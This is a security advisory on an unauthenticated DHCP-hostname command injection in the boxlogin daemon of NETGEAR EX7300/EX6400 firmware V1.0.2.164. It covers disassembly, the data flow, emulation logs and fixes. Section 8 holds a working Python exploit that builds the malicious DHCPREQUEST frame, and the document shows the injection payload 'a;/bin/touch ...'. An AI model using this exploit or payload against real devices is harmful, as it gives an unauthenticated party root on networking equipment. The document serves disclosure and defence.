# NETGEAR EX7300 V1.0.2.164 - Unauthenticated boxlogin DHCP Option-12 Hostname Command Injection to Root

## 1. Overview

### The analyzed image and the component

The firmware release analyzed here is V1.0.2.164 for the NETGEAR EX7300 (EX7300v1) WiFi extender; the
EX6400 (EX6400v1) belongs to the same train. The vendor archive is `EX7300-EX6400-V1.0.2.164.zip` and
the image inside it is `EX7300V1_EX6400V1_V1.0.2.164.img`. Inside that image the root filesystem is
squashfs-xz with its superblock at 0x170080, and the userland is MIPS32 big-endian with uClibc and
an OpenWrt-style layout. The binary at the center of this advisory is `/usr/sbin/boxlogin`: md5
`19a2d1553bb7204d6c08e974d46bd2dc`, a MIPS big-endian ET_EXEC object with no section headers,
packaged as opkg package `boxlogin` Version 4. Its init script `/etc/init.d/boxlogin` carries
`START=60`, so the record identifies it as a daemon that is started at boot and runs as root.

### The role of the daemon

boxlogin is not a web service and it has no login of its own. It is a resident DHCP observer: the
record describes it as a root daemon that sniffs LAN-side DHCP frames, with a persistent netlink or
raw-socket receive channel. It parses the frame by fixed offsets rather than through a general
packet parser: the IPv4 header begins at frame offset 0x12, the UDP header at 0x26, the UDP
destination port at 0x28, the DHCP payload at 0x2e, and the client hardware address at offset 0x1c
of the DHCP payload. The byte at frame offset 0x12 is also where the handler detects IPv6 (value
0x60) and excludes it. The dispatch function copies 0x224 bytes from frame+0x2e into a local option
buffer and checks the big-endian halfword at frame+0x28 for 67 or 68 - a load-halfword and range
check against 0x43. The verified input frame is described as VLAN-tagged Ethernet followed by IPv4,
UDP and DHCP, and the recorded offsets are consistent with that frame: the IP header sits at 0x12
and the DHCP payload at 0x2e.

### The defect in one paragraph

For a DHCPREQUEST (option 53 = 3) the dispatch function fetches option 12, the hostname option,
with `get_option(optbuf, 0x0c)` and copies it with `strncpy(sp+0xac, ptr, *(ptr-1))`. The length
argument is the DHCP option length byte, so the attacker controls both the content and the copied
length; the only byte the copy adds is a terminator. No allowlist, escape or validation sits
between that copy and the sink. The function then builds a command line with `sprintf` - the format
is `echo %s %s >> /tmp/client_ip_list_tmp`, the first `%s` is a MAC string produced by
`ether_sprintf` from the frame's chaddr, and the second `%s` is the raw hostname - and passes the
resulting 128-byte stack buffer to `system()`. `system()` executes its argument through `/bin/sh
-c`, so the hostname is parsed a second time, by a shell, and the shell runs with the identity of
the boxlogin daemon, which is root. The recorded injection payload is
`a;/bin/touch /tmp/EX7300_C13_TOKEN`; the semicolon ends the echo statement and the marker command
runs. The record also names `$(...)` and backticks as primitives that the same unquoted
interpolation admits, but the verified payload is the statement-separator form.

### Verification boundary

The execution evidence is dispatch-level and uses the original, unmodified vendor binary. The
record's dynamic verification ran `/usr/sbin/boxlogin` under `qemu-mips-static` inside a private
network namespace, with a bind-mounted rootfs and a tmpfs-mounted `/tmp`; a gdbstub was stopped at
main (0x400d20) after loader relocation, and the registers were then set to call the DHCP dispatch
function (0x401628) with a synthetic frame at 0x407fc000, a stack pointer below it and a magic
return address 0x30000000. The frame contained VLAN-tagged Ethernet, IPv4, UDP and a DHCPREQUEST
with option 53 = 3, option 54 = 10.0.0.1, option 61, the magic cookie and a chaddr. The record is
explicit that the daemon's real receive channel - a persistent netlink/raw sniff - could not be
raised under qemu-user, so transport arrival was reproduced by seeding the dispatch call from the
main breakpoint; every instruction of the parse-and-execute path, including the real TCP
configuration lookup, actually ran. No physical extender was driven and no live DHCP frame was
captured from device hardware. Section 9 keeps the two evidence layers separate in the same way the
record does.

### Scope of the claim

Two models are claimed because they share the distribution artifact: EX7300v1 and EX6400v1. The
record states that both are in the same zip, the same image and the same binary. No other NETGEAR
model, firmware generation or hardware revision is claimed. The record also notes a separate
consequence of overlong hostnames - a `sprintf` stack overflow in the same 128-byte buffer - and
states that it is not expanded in this finding; this advisory follows that boundary.

## 2. Vulnerability Summary

### Summary table

| Item | Value established by this record |
|---|---|
| Vendor | NETGEAR |
| Product | EX7300 (EX6400 shares the firmware train), WiFi extender |
| Version | V1.0.2.164 |
| Image | `EX7300V1_EX6400V1_V1.0.2.164.img` inside `EX7300-EX6400-V1.0.2.164.zip` |
| Platform | MIPS32 big-endian, uClibc, OpenWrt layout; squashfs-xz rootfs at 0x170080 |
| Component | `/usr/sbin/boxlogin`, md5 `19a2d1553bb7204d6c08e974d46bd2dc`, ET_EXEC with no section headers |
| Packaging and privilege | opkg package `boxlogin` Version 4; `/etc/init.d/boxlogin` starts it with `START=60` as root |
| Input | DHCP option 12 (hostname) inside a DHCPREQUEST (option 53 = 3) |
| Transport of the verified input | VLAN-tagged Ethernet, IPv4, UDP, DHCP; destination port 67 or 68 |
| Parsed offsets | IPv4 at frame 0x12, UDP at 0x26, dport at 0x28, DHCP payload at 0x2e, chaddr at payload 0x1c |
| Source handling | `strncpy` with the DHCP option length byte; no character filtering or escaping |
| Sink | `sprintf` into a 128-byte stack buffer, then `system()` via `/bin/sh -c` |
| Sister sinks | DHCPACK branch `echo %s %s >> /tmp/client_ip_list`; `sh /usr/sbin/update_arp ...` concatenation |
| Breakout | `a;<cmd>` verified; `$(...)` and backticks documented as available |
| Authentication | none - the sender chooses the message type, option 54 and chaddr |
| Execution identity | root (the daemon's boot identity) |
| Primary CWE | CWE-78 |
| Identifier | no identifier assigned |
| Published score | `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H` = 9.8 (Critical) |

### Mechanics

Reconstructed from the record's disassembly, the path through the dispatch function is:

```c
/* boxlogin DHCP dispatch, reconstructed from the record's disassembly */
if (frame[0x12] == 0x60)                         /* IPv6; rejected        */
    return;
memcpy(optbuf /* sp+0x12c */, frame + 0x2e, 0x224);
if (!((big_endian_halfword(frame + 0x28)) - 0x43 < 2))   /* dport 67/68 */
    return;
if (get_option(optbuf, 53) != 3)                 /* not a DHCPREQUEST     */
    goto ack_branch;
if (!get_option(optbuf, 0x36))                   /* option 54, presence   */
    goto renew_bypass;                           /* reconverges at 0x4018a0 */
hostname = get_option(optbuf, 0x0c);             /* option 12             */
strncpy(sp + 0xac, hostname, *(hostname - 1));   /* length from option    */
mac_str = ether_sprintf(optbuf + 0x1c);          /* fixed-width chaddr    */
if (!strncmp(mac_str, config_get("bridge_mac"), 0x11))
    goto skip;
sprintf(cmd /* 128-byte buffer */,
        "echo %s %s >> /tmp/client_ip_list_tmp", mac_str, hostname);
system(cmd);                                     /* /bin/sh -c, root      */
```

Three decisions carry the finding. The hostname copy is length-bounded by an attacker-controlled
option byte and nothing else. The command construction interpolates that string unquoted, where a
shell's word splitting and operators apply. And the execution interface is `system()`, which in
this uClibc userland invokes `/bin/sh -c` - the component that performs the second parse. The
record's own summary of the assertion is that
`system("echo <mac> <option12> >> /tmp/client_ip_list_tmp")` is concatenation with zero
sanitization.

### Preconditions

1. The attacker can emit a DHCP frame on the LAN segment the extender serves. The record states
   that any host's DHCPREQUEST frame is enough and that a broadcast suffices; a station on the
   Ethernet segment or associated to the 802.11 side can send it.
2. The frame must satisfy the parser's fixed expectations: IPv4 at the recorded offsets, UDP
   destination port 67 or 68, option 53 = 3, option 54 present, a well-formed DHCP option walk, and
   a chaddr that differs from the device's `bridge_mac` - which an attacker-chosen hardware address
   satisfies by construction.
3. Nothing else. No credential, session, token, user interaction, timing window or memory groom is
   involved.

## 3. Authentication Boundary

### The gate is a parser, not an authentication check

The boxlogin daemon has no session concept. The DHCPREQUEST fields the handler inspects are
supplied by whoever sent the frame: the message type in option 53, the server identifier in option
54, the client identifier in option 61, the magic cookie and the chaddr. The record's gate list is
short: the IPv4 version nibble (IPv6 is rejected), the UDP destination port (67 or 68), option 53's
value (3 for the DHCPREQUEST main path), the existence of option 54, and the comparison of the
chaddr-derived MAC string with `bridge_mac`. The option-54 check is an existence gate; the record
describes it as a `beqz` at 0x401748 that bypasses to 0x4018a0, with the paths reconverging, and it
does not describe any value comparison. The chaddr comparison is an inequality test: the sink is
reached when the client's address differs from `bridge_mac`, which is the normal case for any
attacker-chosen MAC.

There is therefore no principal in this exchange from which a privilege requirement could be
derived. This is the reason the published CVSS vector uses Privileges Required: None. The summary's
rejected reading - an authenticated reading that would assign High privileges, giving
`CVSS:3.1/AV:N/AC:L/PR:H/UI:N/S:U/C:H/I:H/A:H` = 7.2 High - is rejected on this same evidence: the
option 54 value and the chaddr are chosen by the sender, and the record's verification frame used a
sender-chosen client MAC and option 54 = 10.0.0.1.

### What the chain does not consume

- It does not need the extender's administrator credentials, a web session, a token or a signed
  configuration object; the record's attack surface describes the input as an unauthenticated
  DHCPREQUEST.
- It does not require the attacker to be the DHCP server, to hold a lease, or to complete a DHCP
  exchange; one request frame is the whole input.
- It does not require a victim to visit a page, click a link or reboot the device; user interaction
  is None.

### Why the boundary does not soften the impact

The daemon is started by `/etc/init.d/boxlogin` with `START=60` and runs as root. A shell obtained
through the hostname therefore executes with device-root authority, not with a confined service
identity. That is the difference between the product's intended DHCP observation function and the
operating system underneath it: the intended function maintains client lists in `/tmp`, while the
injected command can do anything root can do. The record adds that no second gate stands between
the injection and a reverse shell or a `authorized_keys` write.

## 4. Attack Surface

### The surface

The vulnerable surface is the extender's LAN side, specifically the stream of DHCP frames the
boxlogin daemon observes. The daemon's receive path is a persistent sniff over netlink or a raw
socket, and the dispatch function parses the frame with the fixed offsets listed in section 2. The
record's attack-surface statement is compact: the input is any host's DHCPREQUEST frame, a
broadcast suffices, and there is no authentication - DHCP is available as soon as a station is on
the Ethernet segment or associated to the 802.11 side. The frame offsets were verified byte for
byte against the earlier finding in the same family (IP at 0x12, UDP at 0x26, destination port at
0x28, DHCP payload at 0x2e, chaddr at payload offset 0x1c); the record's verification frame was a
VLAN-tagged Ethernet frame, and the recorded offset of the IPv4 header at 0x12 is where a four-byte
802.1Q tag places it.

### Components that narrow out

- IPv6 traffic is excluded by the version check at frame[0x12]: value 0x60 is rejected.
- Non-DHCP traffic and non-UDP-port-67/68 frames are rejected by the port check.
- The DHCPACK branch (option 53 = 5) is not a separate finding: the record treats its
  `echo %s %s >> /tmp/client_ip_list` and the `sh /usr/sbin/update_arp %s connected/arp_device %s
  boxlogin &` constructions as sister sinks of the same root cause in the same handler.
- The configuration lookup `config_get("bridge_mac")` is not attacker input. The record shows the
  config backend is a TCP connection to 127.0.0.1:2313, discovered from the libconfig userland
  library's `socket(2, SOCK_STREAM)` plus `connect` sequence at 0x909. The verification harness
  answered that connection; it is part of the daemon's normal path, not of the injection.
- The record's overlong-hostname `sprintf` overflow is a separate primitive in the same sink; it is
  noted but not analyzed, and this advisory does not claim it.

### What the attacker needs

A station that can put one DHCPREQUEST frame on the segment: a normal Ethernet or 802.11 client.
The frame is self-contained; no prior handshake with the extender, no DHCP lease and no
authentication exchange are involved. The record's verification frame carried option 53 = 3,
option 54 = 10.0.0.1, option 61, the cookie and a chaddr, which is the shape the handler's main
path requires, and the two dynamic runs differed only in the option-12 content.

## 5. Sink Identification

### The command construction

The sink is the formatting and execution pair in the DHCPREQUEST branch:

```c
sprintf(acStack_334,
        "echo %s %s >> /tmp/client_ip_list_tmp",   /* format anchor 0x402904 */
        mac_str, hostname);
system(acStack_334);

/* DHCPACK (option 53 = 5) branch, same function, same packet, same root cause */
sprintf(acStack_334, "echo %s %s >> /tmp/client_ip_list", mac_str, hostname);
system(acStack_334);
/* the branch also concatenates both addresses into */
sh /usr/sbin/update_arp %s connected/arp_device %s boxlogin &
/* and into a sort/uniq pipeline line */
```

The record identifies the format-string anchor at 0x402904 and the reference to it at 0x4017bc. The
target is a 128-byte buffer, `acStack_334` in the recorded decompilation. The second `%s` is the
option-12 hostname exactly as it was copied by `strncpy`. The execution is `system()`, whose
argument is passed to `/bin/sh -c`; the shell is the component that performs the second parse.

### Buffer and payload window

The record states that the `sprintf` target is 128 bytes and that the stable injection window for
the hostname is about 79 bytes. The MAC string that `ether_sprintf` produces is fixed-width, and the
command template around it is a constant, so the room left in the 128-byte target bounds the
hostname. Beyond that window the record notes
a `sprintf` stack overflow in the same construction - a second primitive that this advisory does
not analyze. The verified payload (`a;/bin/touch /tmp/EX7300_C13_TOKEN`) is well inside the stable
window, and the recorded verification frame is reported at 340 bytes total.

### Execution identity and sibling sinks

The identity question is settled by the init script: `/etc/init.d/boxlogin` starts the daemon at
`START=60`, and the record states it runs as root. The verified marker file is the proof that the
hostname's trailing command executed; the record draws the identity conclusion from the daemon's
root start, not from a `uid=` marker in this finding. The sister sinks in the DHCPACK branch and
the `update_arp` concatenation are listed so that a patch scoped only to the REQUEST branch does
not leave the same root cause in place in the same function.

## 6. Source Identification

### The source value

The source is DHCP option 12, the hostname option, extracted by `get_option(optbuf, 0x0c)` in the
DHCPREQUEST branch. The record's option walk sees the standard option layout: option 53 (message
type, value 3 here), option 54 (server identifier, required to be present on the main path), option
12 (hostname), option 61 (client identifier), and the end marker. All of those are attacker-chosen
fields in the recorded frame. The parser's option buffer is a 0x224-byte copy of the frame's DHCP
payload, so the option walk operates on the frame content directly.

### How the value is copied

The decompilation records `strncpy(sp+0xac, ptr, *(ptr-1))`: the destination is a 0xac-offset
buffer within the stack frame, the source is the option-12 value pointer, and the count is the DHCP
option's length byte at `ptr-1`. Only a terminator is added. There is no character-class test, no
metacharacter rejection, no quoting and no shell escaping anywhere between the copy and the
`sprintf`. The record's assertion is that this is zero sanitization.

### The other gates

- Option 54: presence only. The `beqz` at 0x401748 bypasses the main path to 0x4018a0; the record
  states the paths reconverge, so the main sink is reached with the sender's option-54 bytes as
  supplied.
- chaddr: the frame's client hardware address at payload offset 0x1c is rendered to a fixed-width
  MAC string by `fcn.004012a8` (the `ether_sprintf` helper) and copied to `sp+0x18`. The handler
  compares that string with `bridge_mac` using `strncmp(..., ..., 0x11)`. The attacker's chaddr is
  sender-chosen and differs from `bridge_mac` by construction, so the inequality does not block the
  path.
- Length: bounded by the DHCP option length byte, and the record places the stable injection window
  of the surrounding 128-byte `sprintf` at about 79 bytes of hostname.

### What a payload must respect

The payload must fit the DHCP option length byte and the ~79-byte stable window, avoid breaking the
DHCP option walk, and otherwise respect no character class. The record's verified payload uses the
statement separator form `a;<cmd>`; `$(...)` and backticks are documented as additional primitives
because the sink hands the string to `system()`. The recorded frame's option order is 53, 12, 54,
61, 255, with the magic cookie `63825363` in the DHCP fixed header; the hostname itself is the
only variable between the two dynamic runs.

## 7. Data Flow

### End to end

```
[LAN sender]                                   [extender, root]

Ethernet + 802.1Q tag + IPv4 + UDP + DHCPREQUEST
  option 53 = 3
  option 54 present (any value)
  option 61 = client identifier
  option 12 = a;/bin/touch /tmp/EX7300_C13_TOKEN
        |
        |  broadcast frame; no session, no credential, no lease
        v
boxlogin (root daemon started at START=60), persistent LAN sniff
  frame[0x12] = 0x45 (IPv4; 0x60 is rejected)
  frame[0x28] = 67 or 68
  option 53 == 3
  option 54 present (value not checked)
  option 12 -> strncpy(..., *(ptr-1)) -> sp+0xac
  chaddr -> ether_sprintf -> strncmp with bridge_mac -> differs
        |
        v
sprintf(target /* 128 bytes */,
        "echo %s %s >> /tmp/client_ip_list_tmp",
        <mac-string>, "a;/bin/touch /tmp/EX7300_C13_TOKEN")
        |
        v
system() -> /bin/sh -c
        |-- echo <mac> a
        |-- /bin/touch /tmp/EX7300_C13_TOKEN
        +-- redirect tail creates /tmp/client_ip_list_tmp
```

### Properties worth naming

- The taint never crosses a memory-safety boundary in the primary chain: plain string data moves
  from the frame to the option buffer, to the `sprintf` buffer, to the command string and to the
  shell. No overflow is needed for the verified behavior.
- The decisive re-parse is the product's own choice: `system()` is the handler's execution
  interface, so `/bin/sh -c` is guaranteed to be the component that interprets the hostname. The
  shell's statement separator is what the `a;` prefix supplies.
- The `>>` redirection in the template attaches to the injected command and is why the attack run
  leaves `/tmp/client_ip_list_tmp` behind as an empty file; the injected command's own work is the
  marker file.
- The unauthenticated source means there is no state to acquire before the frame. The record's
  control run differs from the attack run only in the option-12 content, which isolates the
  injected command as the source of the marker.

## 8. Exploit Construction

### The shipped PoC

`exploit/netgear_ex7300_boxlogin_dhcp_poc.py` is a stdlib-only Python program that builds the
recorded DHCPREQUEST frame and writes it to the local interface. It accepts `--target` (the IPv4
destination, default `192.0.2.10`, a documentation address), `--port` (the UDP destination, 67 or
68, default 67), `--marker` (the file the injected command creates, default `/tmp/EX7300_C13_TOKEN`), `--mac`
(the client hardware address, default `00:11:22:33:44:55`), `--server-id` (the option-54 value,
default `10.0.0.1`), `--iface` and `--dry-run`.

### Frame construction

```python
def build_request_frame(hostname, chaddr, server_id, target, port):
    opts = bytearray()
    opts += bytes([53, 1, 3])
    opts += bytes([12, len(hostname)]) + hostname
    opts += bytes([54, 4]) + socket.inet_aton(server_id)
    opts += bytes([61, 6]) + chaddr
    opts += bytes([255])

    dhcp = bytearray(240)
    dhcp[0], dhcp[1], dhcp[2], dhcp[3] = 1, 1, 6, 0x11
    dhcp[236:240] = bytes.fromhex("63825363")
    dhcp += opts

    ip = bytearray(20)
    ip[0] = 0x45
    struct.pack_into(">H", ip, 2, 20 + 8 + len(dhcp))
    ip[8], ip[9] = 64, 17
    ip[16:20] = socket.inet_aton(target)
    udp = bytearray(8)
    struct.pack_into(">H", udp, 0, 68)
    struct.pack_into(">H", udp, 2, port)
    struct.pack_into(">H", udp, 4, 8 + len(dhcp))
    eth = b"\xff" * 6 + chaddr + bytes.fromhex("810000010800")
    return eth + bytes(ip) + bytes(udp) + bytes(dhcp)
```

### Payload engineering

The hostname is built as `a;/bin/touch <marker>`. The leading `a` gives the first shell word a
non-empty shape, the semicolon starts the attacker command, and the marker path is the only thing
the command writes. The recorded builder used the same shape with
`/tmp/EX7300_C13_TOKEN`. Because the PoC restricts the marker path to a conservative character set
under /tmp and builds the hostname itself, the delivered exploit has no way to carry a second
command. The
default frame is 340 bytes: 18 bytes of VLAN-tagged Ethernet header, 20 bytes of IPv4, 8 bytes of
UDP and a 294-byte DHCP message (240 fixed bytes plus 54 option bytes). That matches the record's
reported `frame written (340 bytes)` for the attack run.

The recorded synthetic frame used a unicast destination MAC (`aabbccddeeff`) because it was handed
directly to the dispatch function; the PoC addresses the frame to broadcast and writes `--target`
into the IPv4 destination field. The frame layout, the option order, the DHCP fixed-field values
and the DHCPREQUEST message type are the recorded ones. TCP is not involved anywhere; the trigger
is an L2/L3 datagram, and the PoC sends a raw Ethernet frame through an `AF_PACKET` socket, which
is why it requires packet-send permission and a Linux interface. A dry run prints the frame and
exits without sending.

### What the PoC deliberately does not do

- It does not brute-force, guess or use credentials; there are none in this chain.
- It does not install persistence, open an interactive channel, or execute any command other than
  the `touch` on the chosen marker path.
- It does not perform the overlong-hostname overflow; the marker payload stays inside the stable
  window described by the record.
- It defaults to a documentation address (`192.0.2.10`) so that an accidental run does not target
  a real device.

## 9. Dynamic Verification

### Environment and method, stated exactly

| Element | Value in the record |
|---|---|
| Binary | original, unmodified `/usr/sbin/boxlogin` from the V1.0.2.164 image, md5 `19a2d1553bb7204d6c08e974d46bd2dc` |
| Execution | `qemu-mips-static -L <rootfs> -g <port>` under a private `unshare -n -m` namespace |
| Filesystem isolation | bind-mounted rootfs, tmpfs `/tmp` |
| Configuration backend | fake TCP listener on 127.0.0.1:2313 returning a `bridge_mac` value |
| Boundary reached | DHCP dispatch function 0x401628, called from main 0x400d20 with a synthetic frame |
| Frame | VLAN-tagged Ethernet + IPv4 + UDP + DHCPREQUEST, option 53 = 3, option 54 = 10.0.0.1, option 12 = payload |
| Observation | marker file on the harness filesystem and the contents of the two `/tmp` list files |
| Control | same route with option 12 = `benign01` |

The gdbstub sequence is the one the record gives: stop at main after loader relocation, set `a0` to
the synthetic frame address, `sp` below it, `ra` to a magic return address, run the dispatch
function, and observe the return. The attack run's option-12 byte string was
`a;/bin/touch /tmp/EX7300_C13_TOKEN`.

### Results

```
ATTACK
$ hostname = a;/bin/touch /tmp/EX7300_C13_TOKEN
[*] bp at main 400d20: OK
[*] hit: T05thread:10d03;
[*] live sp=40800bd0 -> SC=407fc000
[*] SC readable: 00000000...
[*] G full: OK
[*] frame written (340 bytes)
[*] stop after call: T0bthread:10d03;
[*] post pc=30000000
[+] RCE CONFIRMED: /tmp/EX7300_C13_TOKEN created
[*] list /tmp/client_ip_list_tmp: ''        (created by the redirect tail)
RC=0

CONTROL
$ hostname = benign01
[*] hit: T05thread:10ce9;
[*] G full: OK
[*] stop after call: T0bthread:10ce9;
[*] post pc=30000000
[*] list /tmp/client_ip_list_tmp: '00:00:00:00:00:00 benign01\n'
RC=1
```

The record's assertion is that the two runs differed in exactly one variable, the option-12
content. In the attack run the marker was created and the function returned to the magic address;
the list file existed but was empty. In the control run the marker was absent and the list file
contained the literal line `00:00:00:00:00:00 benign01`, which the record identifies as the normal
sink output and as a byte-for-byte match with the template. That control is the load-bearing
negative: the marker is attributable to the hostname content, not to the surrounding frame.

### Boundary of the evidence

- The transport layer was not observed on a wire. The record states this directly: boxlogin's real
  receive channel is a persistent netlink/raw sniff that could not be raised under qemu-user, so
  the dispatch call after the main loop's receive was reproduced from the main breakpoint with the
  synthetic frame. The binary's parsing, configuration lookup, formatting and `system()` path all
  executed as instructions.
- No physical device was driven. The evidence is the shipped image under emulation plus the
  recorded disassembly.
- The IPv4 verdict is the record's; the verified frame's IPv4 byte at 0x12 was 0x45, its UDP
  destination port at 0x28 was 67, and the DHCP payload at 0x2e began with the recorded fixed
  fields.
- Negatives: no claim is made about persistence across factory reset or reflash, about radio-side
  behavior, about a live DHCP exchange with the real daemon, or about the overlong-hostname
  overflow primitive.

## 10. Reachability and Security Impact

### Reachability

The reachable surface is the extender's LAN-side DHCP observation. In the record's terms the input
is any host's DHCPREQUEST frame, a broadcast suffices, and the protocol is available once a station
is on the Ethernet segment or associated to the 802.11 side. That makes the affected population
every station the extender admits, plus any party who can put a frame on that segment; no
administrative interface, management credential or remote-access configuration is involved. The
published vector's network metric reflects that the input is a network datagram processed by a
network-facing daemon, with no local access requirement; the record itself describes the position
as LAN-adjacent, and no wide-area exposure is asserted by this advisory.

### Impact in concrete terms

Root command execution on the extender means the attacker holds the device's filesystem scope:
configuration values (the daemon reads `bridge_mac` from the configuration backend at
127.0.0.1:2313, which is the same authority the attacker inherits), interface and bridge state, and
the `/tmp` list files the daemon maintains. The record states that a reverse shell or writing
`authorized_keys` has no second gate once the command runs. An extender sits in the LAN path of the
clients it serves, so a root compromise there is a position from which traffic can be observed or
redirected with the platform's own capabilities, and service availability can be taken down at
will. The finding turns a single ordinary-looking DHCP frame into device-root access; it does not
require a crash, an overflow or any memory corruption.

### Boundaries

Not claimed: effects on other NETGEAR models or firmware versions, persistence across factory
reset or reflash, radio-firmware behavior, a live end-to-end DHCP wire exploit against a physical
unit, or exploitation of the overlong-hostname overflow. The verification boundary in section 9 is
the same boundary that limits these claims.

## 11. Fix Recommendations

1. Allowlist the hostname before use. Restrict option 12 to `[A-Za-z0-9._-]` and reject anything
   else before the value is copied or used. The record's first recommendation is exactly this
   character-class list; it is a positive validation, not a blocklist of shell metacharacters.
2. Remove the shell from the list-update path. Replace the `system("echo ...")` construction with
   `fopen`/`fprintf` (or equivalent) writing the MAC and hostname to
   `/tmp/client_ip_list_tmp`; the record names this as the second half of the fix. With no shell in
   the path, the hostname cannot become command text even if validation is later weakened.
3. Fix the 128-byte `sprintf` target. The record notes that the same `sprintf` has a stack
   overflow for overlong hostnames; a bounded formatter and a length check belong in the same
   patch.
4. Fix the sister sinks. The DHCPACK branch's `echo %s %s >> /tmp/client_ip_list` and the
   `sh /usr/sbin/update_arp %s connected/arp_device %s boxlogin &` concatenation are the same root
   cause in the same function. The record's fix recommendation covers them explicitly; a patch that
   only touches the REQUEST branch leaves the sibling.
5. Add a regression test. A DHCPREQUEST with option 12 = `a;/bin/true` should never produce the
   trailing command, and an overlong hostname should never overrun the list buffer. The test should
   cover both models in the train because they share the image.
6. Operator-side, until a fixed firmware is available: any station on the extender's LAN segment
   can trigger this with one frame. Do not treat administrative credentials, session state or DHCP
   server configuration as a boundary for it. Segment untrusted clients away from the primary LAN
   where the deployment permits, and review `/tmp/client_ip_list_tmp` and `/tmp/client_ip_list` for
   hostname fields containing shell metacharacters where those files can be read.
7. Defence in depth: if the platform permits, run the DHCP observer with reduced privilege so that
   a bug in this daemon no longer maps directly to device-root compromise. This is a blast-radius
   control, not a substitute for the parsing and formatting fixes.

## 12. CWE

The record classifies the issue as CWE-78, Improper Neutralization of Special Elements used in an
OS Command (OS command injection), and that classification is the one this advisory carries. The
elements fit the class directly: an attacker-controlled string is copied without neutralization,
interpolated into a command line, and executed by `system()`, which supplies `/bin/sh -c` and a
second parse. The length byte in the `strncpy` controls how much of the option value enters the
buffer; it does not neutralize any shell metacharacter. The sibling constructions in the DHCPACK
branch and the `update_arp` concatenation are the same class in the same handler.

No second CWE identifier is recorded for this issue. The input-handling gap at the option-12 copy
is the mechanism by which the command injection is reached, not a separately recorded
classification; the same reasoning applies to the missing shell-output escaping at the sink. The
overlong-hostname stack overflow noted in the record is a distinct primitive that the record
explicitly does not expand, and it is not folded into this CWE assignment.

---

Written by the 0day Rubbish Research Team.
